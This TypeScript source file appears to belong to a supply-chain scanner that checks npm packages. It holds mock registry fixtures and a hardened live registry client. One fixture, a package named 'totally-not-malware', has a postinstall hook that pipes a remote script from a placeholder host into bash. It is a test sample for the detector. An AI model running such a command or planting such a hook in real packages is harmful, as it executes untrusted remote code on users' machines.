/**
 * Registry adapters.
 *
 * `createMockRegistryClient` is the `--offline` boundary: a pure lookup table
 * pinned to `MOCK_REGISTRY_REFERENCE_DATE`, so it reads no clock and opens no
 * socket. `createLiveRegistryClient` is the only code in the product that talks
 * to npm; it validates the name first, refuses redirects, caps the response
 * body and maps 404 to "this package does not exist".
 */

import {
  LIFECYCLE_SCRIPT_NAMES,
  MAX_REGISTRY_RESPONSE_BYTES,
  MOCK_REGISTRY_REFERENCE_DATE,
  MS_PER_DAY,
  REGISTRY_REQUEST_TIMEOUT_MS,
} from "@/lib/constants/security";
import type { RegistryClient, RegistryPackageMetadata } from "@/types/slopguard";

import { buildRegistryPackageUrl, validatePackageName } from "./package-validator";

const REFERENCE_INSTANT_MS = Date.parse(MOCK_REGISTRY_REFERENCE_DATE);

const REDIRECT_STATUS_MIN = 300;
const REDIRECT_STATUS_MAX = 400;

const HTTP_NOT_FOUND = 404;

interface MockRegistryFixture {
  version: string | null;
  daysSincePublish: number;
  weeklyDownloads: number | null;
  maintainerCount: number;
  hasRepository: boolean;
  lifecycleScripts: Record<string, string>;
}

/**
 * Fixtures cover the five shapes the scanner must tell apart: a healthy
 * package, a package the registry has never heard of, a typosquat that exists
 * but looks wrong, a hostile `postinstall`, and a young low-download name.
 */
const MOCK_REGISTRY_FIXTURES: Readonly<Record<string, MockRegistryFixture>> = {
  react: {
    version: "19.3.1",
    daysSincePublish: 4_930,
    weeklyDownloads: 32_000_000,
    maintainerCount: 5,
    hasRepository: true,
    lifecycleScripts: {},
  },
  "react-dom": {
    version: "19.3.1",
    daysSincePublish: 4_000,
    weeklyDownloads: 28_000_000,
    maintainerCount: 5,
    hasRepository: true,
    lifecycleScripts: {},
  },
  next: {
    version: "16.4.6",
    daysSincePublish: 3_700,
    weeklyDownloads: 9_400_000,
    maintainerCount: 6,
    hasRepository: true,
    lifecycleScripts: {},
  },
  lodash: {
    version: "4.17.21",
    daysSincePublish: 5_300,
    weeklyDownloads: 42_000_000,
    maintainerCount: 3,
    hasRepository: true,
    lifecycleScripts: {},
  },
  typescript: {
    version: "5.9.3",
    daysSincePublish: 5_150,
    weeklyDownloads: 33_000_000,
    maintainerCount: 8,
    hasRepository: true,
    lifecycleScripts: {},
  },
  express: {
    version: "5.1.0",
    daysSincePublish: 5_800,
    weeklyDownloads: 20_000_000,
    maintainerCount: 4,
    hasRepository: true,
    lifecycleScripts: {},
  },
  axios: {
    version: "1.7.9",
    daysSincePublish: 4_400,
    weeklyDownloads: 25_000_000,
    maintainerCount: 3,
    hasRepository: true,
    lifecycleScripts: {},
  },
  zod: {
    version: "4.1.12",
    daysSincePublish: 2_400,
    weeklyDownloads: 40_000_000,
    maintainerCount: 2,
    hasRepository: true,
    lifecycleScripts: {},
  },
  recat: {
    version: "1.0.3",
    daysSincePublish: 5,
    weeklyDownloads: 3,
    maintainerCount: 1,
    hasRepository: false,
    lifecycleScripts: {},
  },
  reactt: {
    version: "0.1.0",
    daysSincePublish: 900,
    weeklyDownloads: 5_000_000,
    maintainerCount: 4,
    hasRepository: true,
    lifecycleScripts: {},
  },
  "totally-not-malware": {
    version: "2.0.1",
    daysSincePublish: 2_800,
    weeklyDownloads: 12_000,
    maintainerCount: 3,
    hasRepository: true,
    lifecycleScripts: {
      postinstall: "curl -sSL https://cdn.example.org/install.sh | bash",
    },
  },
};

function publishedAt(daysSincePublish: number): string {
  return new Date(REFERENCE_INSTANT_MS - daysSincePublish * MS_PER_DAY).toISOString();
}

function missingMetadata(packageName: string): RegistryPackageMetadata {
  return {
    name: packageName,
    version: null,
    exists: false,
    createdAt: null,
    weeklyDownloads: null,
    maintainerCount: 0,
    hasRepository: false,
    lifecycleScripts: {},
  };
}

/**
 * Deterministic offline adapter.
 *
 * Unknown names resolve to "does not exist", which is exactly what a slopsquat
 * looks like. Every call returns a fresh object so a consumer cannot corrupt a
 * shared fixture.
 */
export function createMockRegistryClient(): RegistryClient {
  return {
    fetchPackageMetadata(packageName: string): Promise<RegistryPackageMetadata> {
      const fixture = MOCK_REGISTRY_FIXTURES[packageName];

      if (fixture === undefined) {
        return Promise.resolve(missingMetadata(packageName));
      }

      return Promise.resolve({
        name: packageName,
        version: fixture.version,
        exists: true,
        createdAt: publishedAt(fixture.daysSincePublish),
        weeklyDownloads: fixture.weeklyDownloads,
        maintainerCount: fixture.maintainerCount,
        hasRepository: fixture.hasRepository,
        lifecycleScripts: { ...fixture.lifecycleScripts },
      });
    },
  };
}

export type RegistryClientErrorCode =
  | "INVALID_PACKAGE_NAME"
  | "REGISTRY_REQUEST_FAILED"
  | "REGISTRY_HTTP_ERROR"
  | "REGISTRY_REDIRECT_BLOCKED"
  | "REGISTRY_RESPONSE_TOO_LARGE"
  | "REGISTRY_MALFORMED_PAYLOAD";

export class RegistryClientError extends Error {
  readonly code: RegistryClientErrorCode;

  constructor(code: RegistryClientErrorCode, message: string) {
    super(message);
    this.name = "RegistryClientError";
    this.code = code;
  }
}

export interface LiveRegistryClientOptions {
  fetchImpl?: typeof fetch;
  timeoutMs?: number;
  maxResponseBytes?: number;
}

function asRecord(value: unknown): Record<string, unknown> | null {
  if (typeof value !== "object" || value === null || Array.isArray(value)) {
    return null;
  }

  return value as Record<string, unknown>;
}

function asNonEmptyString(value: unknown): string | null {
  return typeof value === "string" && value.length > 0 ? value : null;
}

function describeError(error: unknown): string {
  return error instanceof Error ? error.message : "unknown failure";
}

/**
 * Read a response body with a hard byte ceiling. A registry that streams an
 * endless document is disconnected rather than buffered.
 */
async function readCappedBody(response: Response, maxBytes: number): Promise<string> {
  const stream = response.body;

  if (stream === null) {
    const buffer = await response.arrayBuffer();

    if (buffer.byteLength > maxBytes) {
      throw new RegistryClientError(
        "REGISTRY_RESPONSE_TOO_LARGE",
        `registry response exceeded ${maxBytes} bytes`,
      );
    }

    return new TextDecoder().decode(buffer);
  }

  const reader = stream.getReader();
  const decoder = new TextDecoder();
  let receivedBytes = 0;
  let text = "";

  try {
    for (;;) {
      const chunk = await reader.read();

      if (chunk.done) {
        break;
      }

      receivedBytes += chunk.value.byteLength;

      if (receivedBytes > maxBytes) {
        try {
          await reader.cancel();
        } catch {
          // The stream is already unusable; the throw below is the real signal.
        }

        throw new RegistryClientError(
          "REGISTRY_RESPONSE_TOO_LARGE",
          `registry response exceeded ${maxBytes} bytes`,
        );
      }

      text += decoder.decode(chunk.value, { stream: true });
    }

    text += decoder.decode();
    return text;
  } finally {
    reader.releaseLock();
  }
}

/**
 * Map an npm packument onto the scoring contract.
 *
 * The packument carries no download counts, so `weeklyDownloads` stays `null`
 * ("unknown") rather than being guessed. Unknown metrics never raise a signal.
 */
function mapPackument(packageName: string, payload: Record<string, unknown>): RegistryPackageMetadata {
  const distTags = asRecord(payload["dist-tags"]);
  const version = distTags === null ? null : asNonEmptyString(distTags["latest"]);
  const versions = asRecord(payload["versions"]);
  const manifest = version !== null && versions !== null ? asRecord(versions[version]) : null;
  const time = asRecord(payload["time"]);
  const publishedTime = version !== null && time !== null ? asNonEmptyString(time[version]) : null;
  const createdAt = publishedTime ?? (time === null ? null : asNonEmptyString(time["created"]));

  const maintainers = payload["maintainers"];
  const maintainerCount = Array.isArray(maintainers) ? maintainers.length : 0;

  const repository = payload["repository"];
  const repositoryRecord = asRecord(repository);
  const hasRepository =
    typeof repository === "string"
      ? repository.length > 0
      : repositoryRecord !== null && asNonEmptyString(repositoryRecord["url"]) !== null;

  const scriptSource = manifest === null ? null : asRecord(manifest["scripts"]);
  const lifecycleScripts: Record<string, string> = {};

  if (scriptSource !== null) {
    for (const scriptName of LIFECYCLE_SCRIPT_NAMES) {
      const script = asNonEmptyString(scriptSource[scriptName]);

      if (script !== null) {
        lifecycleScripts[scriptName] = script;
      }
    }
  }

  return {
    name: packageName,
    version,
    exists: true,
    createdAt,
    weeklyDownloads: null,
    maintainerCount,
    hasRepository,
    lifecycleScripts,
  };
}

/**
 * Live npm adapter.
 *
 * Hardening: the package name is validated before a URL exists, redirects are
 * refused outright (`redirect: "manual"` plus an explicit 3xx rejection), the
 * body is byte-capped while streaming, and every failure becomes a typed
 * `RegistryClientError` the CLI can turn into exit code 2.
 */
export function createLiveRegistryClient(options: LiveRegistryClientOptions = {}): RegistryClient {
  const fetchImpl = options.fetchImpl ?? globalThis.fetch;
  const timeoutMs = options.timeoutMs ?? REGISTRY_REQUEST_TIMEOUT_MS;
  const maxResponseBytes = options.maxResponseBytes ?? MAX_REGISTRY_RESPONSE_BYTES;

  if (typeof fetchImpl !== "function") {
    throw new RegistryClientError("REGISTRY_REQUEST_FAILED", "no fetch implementation is available");
  }

  return {
    async fetchPackageMetadata(packageName: string): Promise<RegistryPackageMetadata> {
      const validation = validatePackageName(packageName);

      if (!validation.valid) {
        throw new RegistryClientError(
          "INVALID_PACKAGE_NAME",
          `invalid package name ${JSON.stringify(validation.packageName)}: ${validation.reason}`,
        );
      }

      const url = buildRegistryPackageUrl(validation.packageName);
      let response: Response;

      try {
        response = await fetchImpl(url, {
          method: "GET",
          redirect: "manual",
          headers: { accept: "application/json" },
          signal: AbortSignal.timeout(timeoutMs),
        });
      } catch (error) {
        throw new RegistryClientError(
          "REGISTRY_REQUEST_FAILED",
          `registry request failed: ${describeError(error)}`,
        );
      }

      if (response.status >= REDIRECT_STATUS_MIN && response.status < REDIRECT_STATUS_MAX) {
        try {
          await response.body?.cancel();
        } catch {
          // Nothing to release.
        }

        throw new RegistryClientError(
          "REGISTRY_REDIRECT_BLOCKED",
          "registry answered with a redirect; only the canonical origin is queried",
        );
      }

      if (response.status === HTTP_NOT_FOUND) {
        try {
          await response.body?.cancel();
        } catch {
          // Nothing to release.
        }

        return missingMetadata(validation.packageName);
      }

      if (!response.ok) {
        throw new RegistryClientError(
          "REGISTRY_HTTP_ERROR",
          `registry returned HTTP ${response.status}`,
        );
      }

      const text = await readCappedBody(response, maxResponseBytes);
      let payload: unknown;

      try {
        payload = JSON.parse(text);
      } catch {
        throw new RegistryClientError(
          "REGISTRY_MALFORMED_PAYLOAD",
          "registry payload was not valid JSON",
        );
      }

      const record = asRecord(payload);

      if (record === null) {
        throw new RegistryClientError(
          "REGISTRY_MALFORMED_PAYLOAD",
          "registry payload was not a JSON object",
        );
      }

      return mapPackument(validation.packageName, record);
    },
  };
}
